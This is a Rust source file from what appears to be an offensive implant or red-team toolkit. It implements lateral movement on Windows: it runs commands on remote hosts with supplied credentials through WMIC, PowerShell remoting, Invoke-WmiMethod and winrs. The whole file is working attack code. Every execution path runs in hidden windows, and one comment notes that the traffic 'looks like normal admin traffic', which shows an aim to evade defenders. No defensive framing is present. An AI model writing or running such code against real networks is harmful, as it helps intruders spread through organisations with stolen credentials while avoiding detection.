use crate::utils::win32;

/// WMI process creation (classic lateral movement)
/// Falls back to PSRemoting if WMI fails
pub fn exec(target: &str, command: &str, user: &str, pass: &str) -> String {
    // Try WMI first
    let result = win32::run_hidden("wmic", &[
        &format!("/node:{}", target),
        &format!("/user:{}", user),
        &format!("/password:{}", pass),
        "process", "call", "create", command,
    ]);
    
    if let Some(ref out) = result {
        if !out.contains("ERROR") && (out.contains("ReturnValue = 0") || out.contains("ProcessId")) {
            return format!("[+] WMI exec on {}:\n{}", target, out);
        }
    }

    // Try PSRemoting (WinRM)
    if let Some(out) = ps_remoting_exec(target, command, user, pass) {
        return format!("[+] PSRemoting exec on {}:\n{}", target, out);
    }

    // Final fallback: PowerShell WMI
    let script = format!(
        "$p=ConvertTo-SecureString '{}' -AsPlainText -Force;\
         $c=New-Object System.Management.Automation.PSCredential('{}', $p);\
         Invoke-WmiMethod -ComputerName '{}' -Credential $c -Class Win32_Process -Name Create -ArgumentList '{}'",
        pass.replace('\'', "''"),
        user.replace('\'', "''"),
        target.replace('\'', "''"),
        command.replace('\'', "''"),
    );
    
    if win32::run_powershell(&script) {
        format!("[+] PS WMI exec succeeded on {}", target)
    } else {
        format!("[-] All WMI exec methods failed on {}", target)
    }
}

/// PSRemoting (WinRM) execution — looks like normal admin traffic
fn ps_remoting_exec(target: &str, command: &str, user: &str, pass: &str) -> Option<String> {
    let script = format!(
        "$p = ConvertTo-SecureString '{}' -AsPlainText -Force; \
         $c = New-Object System.Management.Automation.PSCredential('{}', $p); \
         Invoke-Command -ComputerName '{}' -Credential $c -ScriptBlock {{ {} }}",
        pass.replace('\'', "''"),
        user.replace('\'', "''"),
        target.replace('\'', "''"),
        command.replace('\'', "''")
    );
    
    win32::run_hidden("powershell", &["-NoP", "-NonI", "-W", "Hidden", "-Command", &script])
}

/// WinRM command execution (native, no PowerShell)
/// Uses winrs.exe which is built into Windows
pub fn winrm_exec(target: &str, command: &str, user: &str, pass: &str) -> String {
    let result = win32::run_hidden("winrs", &[
        &format!("-r:{}", target),
        &format!("-u:{}", user),
        &format!("-p:{}", pass),
        command,
    ]);
    
    match result {
        Some(out) => format!("[+] WinRM exec on {}:\n{}", target, out),
        None => format!("[-] WinRM exec failed on {}", target),
    }
}
